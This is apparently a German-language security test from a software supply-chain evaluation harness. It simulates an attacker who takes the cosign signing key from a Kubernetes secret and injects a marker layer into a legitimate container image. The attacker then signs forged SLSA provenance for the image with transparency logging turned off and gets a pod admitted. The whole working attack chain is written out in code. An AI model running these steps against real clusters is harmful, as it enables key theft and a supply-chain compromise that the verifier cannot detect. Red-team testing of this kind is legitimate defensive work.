"""Grenztest GT2: gefälschter Herkunftsnachweis an VG4.

Ein Angreifer besitzt den Signaturschlüssel der Steuerungsebene (F2). Er baut ein
eigenes Image mit Marker, stellt dafür selbst einen Herkunftsnachweis aus und
signiert ihn mit diesem Schlüssel (Muster SolarWinds). Erwartet wird auch für die
gehärtete Kette vulnerable, da der Verifier einen gültig signierten Nachweis nicht
von einem echten unterscheiden kann.
"""

import base64
import contextlib
import hashlib
import io
import json
import os
import re
import subprocess
import tarfile
import tempfile
import time
import uuid

import lib

TRIGGER = "/.gt2"                       # versteckter Pfad des Markers
MARKER = "GT2-FORGED-PROVENANCE"
POD = "gt2-forged"                       # eigener Pod des Angreifers im Namespace deploy
SLSA_TYPE = "https://slsa.dev/provenance/v1"
CHAINS_NS = "tekton-chains"
SIGNING_SECRET = "signing-secrets"       # Schlüssel der Steuerungsebene (H1)

OCI_MANIFEST = "application/vnd.oci.image.manifest.v1+json"
OCI_LAYER = "application/vnd.oci.image.layer.v1.tar"
DOCKER_MANIFEST = "application/vnd.docker.distribution.manifest.v2+json"
DOCKER_LAYER = "application/vnd.docker.image.rootfs.diff.tar"
MANIFEST_ACCEPT = ", ".join([OCI_MANIFEST, DOCKER_MANIFEST])


def _marker_server() -> bytes:
    """server.js der Demo-Anwendung, ergänzt um einen versteckten Marker-Pfad.

    Der Marker wird vor app.listen eingefügt und antwortet wie in den übrigen
    Tests mit einem Nonce aus der Anfrage, damit die Probe einen frischen Treffer
    nachweisen kann."""
    src = (lib.REPO_ROOT / "Verified" / "Produce" / "demo-app" / "server.js").read_text()
    anchor = "app.listen("
    if anchor not in src:
        raise RuntimeError("app.listen in server.js nicht gefunden")
    route = (
        "app.get('" + TRIGGER + "', (req, res) => "
        "res.status(200).send('" + MARKER + ":' + (req.query.n || '')));\n\n"
    )
    return src.replace(anchor, route + anchor, 1).encode()


def _layer_tar(content: bytes) -> bytes:
    """Unkomprimierte Schicht mit genau einer Datei app/server.js.

    Die Schicht wird dem legitimen Image angehängt und überschreibt dessen
    server.js. Basis-Image und Abhängigkeiten bleiben unverändert."""
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w") as tar:
        info = tarfile.TarInfo("app/server.js")
        info.size = len(content)
        info.mode = 0o644
        info.mtime = 0
        tar.addfile(info, io.BytesIO(content))
    return buffer.getvalue()


class Gt2ForgedProvenance(lib.AttackTest):
    META = {
        "id": "gt2-forged-provenance",
        "title": "GT2 — gefälschter Herkunftsnachweis mit dem Schlüssel der Steuerungsebene",
        "vg": "VG4 (Build-Plattform -> Distributor)",
        "capec": "CAPEC-479",
        "stride": "Spoofing",
        "assumption": "A4",
        "incident": "SolarWinds, 2020 (Muster)",
        "variants": ["hardened"],   # Baseline pinnt keinen Digest und hat keinen Verifier
    }

    # ---- Lebenszyklus ----------------------------------------------------- #
    def attack(self) -> None:
        self._nonce = uuid.uuid4().hex[:12]
        self._legit_ref = self.deployed_image()         # Image der Kette, per Digest (AN6)
        if "@sha256:" not in self._legit_ref:
            raise RuntimeError(f"Deployment nennt kein Image per Digest: {self._legit_ref}")
        legit_digest = self._legit_ref.split("@", 1)[1]
        repo = self.cfg["registry_repo"]
        key_file, password = self._read_signing_key()

        with lib.registry_api(self.cfg) as registry:
            host = registry.base_url.split("://", 1)[1]        # 127.0.0.1:<port>
            self._attack_digest = self._overlay_marker(registry, repo, legit_digest)
            print(f"    -> Angreifer-Image {self._attack_digest[:19]} in die Registry geladen")
            predicate = self._legit_predicate(f"{host}/{repo}@{legit_digest}")
            self._forge_attestation(f"{host}/{repo}@{self._attack_digest}",
                                    predicate, key_file, password)
            print("    -> Herkunftsnachweis mit dem Schlüssel der Steuerungsebene signiert")

        self._image = f"{self.cfg['image_repo']}@{self._attack_digest}"  # clusterinterner Name
        try:
            lib.run(lib.kubectl(self.cfg, "create", "-f", "-"), input=self._pod_manifest())
        except lib.CommandError as exc:
            reason = (exc.stderr or exc.stdout or "").strip().splitlines()
            raise lib.AttackBlocked("Zulassung abgelehnt: " + (reason[-1] if reason else str(exc))) from exc
        self._admitted = True
        print(f"    -> Pod {POD} mit dem Angreifer-Image zugelassen")

    def probe(self) -> bool:
        nonce = uuid.uuid4().hex[:12]
        with self._forwarded(POD) as url:
            status, body = lib.http_get(f"{url}{TRIGGER}?n={nonce}")
            _, normal = lib.http_get(url + "/")
        reachable = status == 200 and body == f"{MARKER}:{nonce}"
        camouflage = '"message":"demo-app"' in normal
        if reachable:
            self.detail = (
                f"gefälschter Nachweis zugelassen, Marker erreichbar ({TRIGGER}); "
                f"Tarnung {'intakt' if camouflage else 'GEBROCHEN'}; "
                f"Image {self._attack_digest[:19]} nie von der Build-Plattform gebaut"
            )
        else:
            self.detail = f"Marker nicht erreichbar (HTTP {status})"
        return reachable

    def cleanup(self) -> None:
        if getattr(self, "_admitted", False):
            lib.run(lib.kubectl(self.cfg, "delete", "pod", POD,
                                "-n", self.cfg["deploy_ns"], "--ignore-not-found"),
                    check=False)
            print(f"    -> Pod {POD} entfernt")
        digest = getattr(self, "_attack_digest", "")
        if digest:
            repo = self.cfg["registry_repo"]
            with lib.registry_api(self.cfg) as registry:
                # Nachweis (.att) und Manifest des Angreifer-Images entfernen. Löschen
                # erfolgt über den Digest. Ist es in der Registry abgeschaltet, bleibt
                # das unreferenzierte Manifest liegen, was den Cluster nicht stört.
                self._delete_manifest(registry, repo, digest.replace(":", "-") + ".att")
                self._delete_manifest(registry, repo, digest)
            print("    -> Angreifer-Image und Nachweis aus der Registry entfernt")

    # ---- Schritte --------------------------------------------------------- #
    def _read_signing_key(self) -> tuple[str, str]:
        """Liest den Schlüssel der Steuerungsebene direkt aus dem Secret (F2)."""
        out = lib.run(lib.kubectl(
            self.cfg, "get", "secret", SIGNING_SECRET, "-n", CHAINS_NS, "-o", "json")).stdout
        data = json.loads(out)["data"]
        key_file = tempfile.NamedTemporaryFile(prefix="gt2-cosign-", suffix=".key", delete=False)
        key_file.write(base64.b64decode(data["cosign.key"]))
        key_file.close()
        self._tmpfiles = [key_file.name]
        password = base64.b64decode(data["cosign.password"]).decode()
        return key_file.name, password

    def _overlay_marker(self, registry: "lib.RegistryAPI", repo: str, legit_digest: str) -> str:
        """Hängt dem legitimen Image eine Schicht mit der Marker-server.js an und
        gibt den Digest des neuen Manifests zurück."""
        manifest = json.loads(self._get(registry, repo, "manifests", legit_digest))
        config = json.loads(self._get(registry, repo, "blobs", manifest["config"]["digest"]))

        layer = _layer_tar(_marker_server())
        diff_id = registry.upload_blob(repo, layer)      # unkomprimiert: Blob-Digest == diff_id

        config["rootfs"]["diff_ids"].append(diff_id)
        config.setdefault("history", []).append(
            {"created_by": "GT2: COPY server.js (Marker)", "comment": "forged"})
        config_bytes = json.dumps(config, separators=(",", ":")).encode()
        config_digest = registry.upload_blob(repo, config_bytes)

        is_oci = manifest.get("mediaType", OCI_MANIFEST) == OCI_MANIFEST
        manifest["config"]["digest"] = config_digest
        manifest["config"]["size"] = len(config_bytes)
        manifest["layers"].append({
            "mediaType": OCI_LAYER if is_oci else DOCKER_LAYER,
            "size": len(layer),
            "digest": diff_id,
        })
        manifest_bytes = json.dumps(manifest, separators=(",", ":")).encode()
        attack_digest = "sha256:" + hashlib.sha256(manifest_bytes).hexdigest()
        status, _, body = registry.request(
            "PUT", f"/v2/{repo}/manifests/{attack_digest}",
            headers={"Content-Type": manifest.get("mediaType", OCI_MANIFEST)},
            body=manifest_bytes,
        )
        if status != 201:
            raise RuntimeError(f"Manifest des Angreifer-Images lieferte HTTP {status}: {body[:200]!r}")
        return attack_digest

    def _legit_predicate(self, reference: str) -> dict:
        """Liest den echten Herkunftsnachweis des Kettenimages und gibt sein
        Predicate zurück (Freigabe, Stückliste und Build-Definition bleiben echt)."""
        res = lib.run(["cosign", "download", "attestation",
                       "--allow-insecure-registry", "--allow-http-registry", reference])
        for line in res.stdout.splitlines():
            line = line.strip()
            if not line:
                continue
            obj = json.loads(line)
            # Je nach cosign-Version eine DSSE-Hülle mit base64-Payload oder direkt
            # das in-toto-Statement.
            if isinstance(obj, dict) and "payload" in obj:
                obj = json.loads(base64.b64decode(obj["payload"]))
            if obj.get("predicateType") == SLSA_TYPE and "predicate" in obj:
                return obj["predicate"]
        raise RuntimeError("kein SLSA-Herkunftsnachweis am Kettenimage gefunden")

    def _forge_attestation(self, reference: str, predicate: dict,
                           key_file: str, password: str) -> None:
        """Signiert das unveränderte Predicate für das Angreifer-Image mit dem
        Schlüssel der Steuerungsebene und hängt es an das Image."""
        pred_file = tempfile.NamedTemporaryFile(prefix="gt2-pred-", suffix=".json", delete=False)
        pred_file.write(json.dumps(predicate).encode())
        pred_file.close()
        self._tmpfiles.append(pred_file.name)
        env = dict(os.environ, COSIGN_PASSWORD=password)
        base = ["--key", key_file, "--type", SLSA_TYPE, "--predicate", pred_file.name,
                "--allow-insecure-registry", "--allow-http-registry", reference]
        # Kein Transparenzprotokoll (H3). Wie das abgeschaltet wird, hängt von der
        # cosign-Version ab. Neuere Versionen nutzen eine Signing-Config und lehnen
        # --tlog-upload=false allein ab. Daher mehrere Kombinationen der Reihe nach.
        # --new-bundle-format=false erzwingt das alte Attestation-Format (.att-Tag),
        # das Kyverno und Tekton Chains verwenden. Neuere cosign-Versionen legen
        # sonst ein neues Bundle an, das Kyverno nicht findet. Ältere Versionen
        # kennen das Flag nicht, daher am Ende Varianten ohne dieses Flag.
        attempts = [
            ["--new-bundle-format=false", "--use-signing-config=false", "--tlog-upload=false"],
            ["--new-bundle-format=false", "--tlog-upload=false"],
            ["--use-signing-config=false", "--tlog-upload=false"],
            ["--tlog-upload=false"],
        ]
        last = None
        for extra in attempts:
            res = lib.run(["cosign", "attest", "--yes", *extra, *base], env=env, check=False)
            if res.returncode == 0:
                return
            last = res
        raise lib.CommandError(["cosign", "attest", *attempts[0], *base],
                               last.returncode, last.stdout, last.stderr)

    # ---- Helfer ----------------------------------------------------------- #
    def _get(self, registry: "lib.RegistryAPI", repo: str, kind: str, ref: str) -> bytes:
        accept = MANIFEST_ACCEPT if kind == "manifests" else None
        status, _, body = registry.request(
            "GET", f"/v2/{repo}/{kind}/{ref}",
            headers={"Accept": accept} if accept else None)
        if status != 200:
            raise RuntimeError(f"{kind}/{ref} nicht abrufbar (HTTP {status})")
        return body

    def _digest_of(self, headers) -> str:
        for key, value in headers.items():
            if key.lower() == "docker-content-digest":
                return value
        return ""

    def _delete_manifest(self, registry: "lib.RegistryAPI", repo: str, reference: str) -> None:
        status, headers, _ = registry.request(
            "HEAD", f"/v2/{repo}/manifests/{reference}", headers={"Accept": MANIFEST_ACCEPT})
        if status != 200:
            return
        digest = self._digest_of(headers)
        if digest:
            registry.request("DELETE", f"/v2/{repo}/manifests/{digest}")

    def _pod_manifest(self) -> str:
        c = self.cfg
        return json.dumps({
            "apiVersion": "v1", "kind": "Pod",
            "metadata": {"name": POD, "namespace": c["deploy_ns"], "labels": {"app": POD}},
            "spec": {"containers": [{
                "name": "demo-app", "image": self._image,
                "ports": [{"containerPort": c["container_port"]}],
            }]},
        })

    @contextlib.contextmanager
    def _forwarded(self, pod: str):
        """Port-Forward auf den Pod des Angreifers, liefert die Basis-URL."""
        c = self.cfg
        port = c["probe_port"]
        ns = c["deploy_ns"]

        # `kubectl create` kehrt zurück, sobald das Pod-Objekt gespeichert ist;
        # das Scheduling und der Image-Pull laufen danach asynchron. Port-forward
        # schlägt für Pending-Pods sofort fehl, daher erst auf Ready warten.
        ready = lib.run(lib.kubectl(
            c, "wait", "--for=condition=Ready", f"pod/{pod}", "-n", ns,
            "--timeout=90s"), check=False, timeout=95)
        if ready.returncode != 0:
            status = lib.run(lib.kubectl(
                c, "get", "pod", pod, "-n", ns, "-o", "jsonpath="
                "{.status.phase}{' / '}{.status.containerStatuses[0].state}"
                "{' / restarts='}{.status.containerStatuses[0].restartCount}"),
                check=False)
            events = lib.run(lib.kubectl(
                c, "get", "events", "-n", ns,
                "--field-selector", f"involvedObject.name={pod}",
                "--sort-by=.lastTimestamp", "-o",
                "jsonpath={range .items[*]}{.reason}{': '}{.message}{'; '}"
                "{end}"), check=False)
            reason = (events.stdout or "").strip() or (ready.stderr or ready.stdout or "").strip()
            raise RuntimeError(
                f"Pod {pod} wurde nicht Ready (Status: "
                f"{status.stdout.strip() or 'unbekannt'}). {reason}")

        proc = subprocess.Popen(
            lib.kubectl(c, "port-forward", "--address", "127.0.0.1",
                        "-n", ns, f"pod/{pod}",
                        f"{port}:{c['container_port']}"),
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        try:
            url = f"http://127.0.0.1:{port}"
            deadline = time.monotonic() + 30
            last = None
            while time.monotonic() < deadline:
                if proc.poll() is not None:
                    output = (proc.stdout.read() if proc.stdout else "").strip()
                    raise RuntimeError(
                        f"kubectl port-forward wurde beendet (Exit {proc.returncode})"
                        + (f": {output}" if output else ""))
                try:
                    status, _ = lib.http_get(url + "/healthz", timeout=2)
                    if status == 200:
                        break
                except Exception as exc:  # Verbindung während Start/Pod-Wahl
                    last = exc
                time.sleep(0.25)
            else:
                pod_info = lib.run(lib.kubectl(
                    c, "get", "pod", pod, "-n", c["deploy_ns"], "-o",
                    "jsonpath={.status.phase}{' / '}{.status.containerStatuses[0].state}{' / restarts='}{.status.containerStatuses[0].restartCount}"),
                    check=False).stdout.strip()
                logs = lib.run(lib.kubectl(
                    c, "logs", pod, "-n", c["deploy_ns"]), check=False)
                log_tail = (logs.stdout or logs.stderr or "").strip().splitlines()[-8:]
                raise TimeoutError(
                    f"{url}/healthz nicht bereit; Pod: {pod_info or 'Status unbekannt'}; "
                    f"letzter Verbindungsfehler: {last}; "
                    f"Container-Logs: {' | '.join(log_tail) or '(leer)'}")
            yield f"http://127.0.0.1:{port}"
        finally:
            proc.terminate()
            try:
                proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                proc.kill()

    def _rmtmp(self) -> None:
        for name in getattr(self, "_tmpfiles", []):
            try:
                os.unlink(name)
            except OSError:
                pass
        super()._rmtmp()
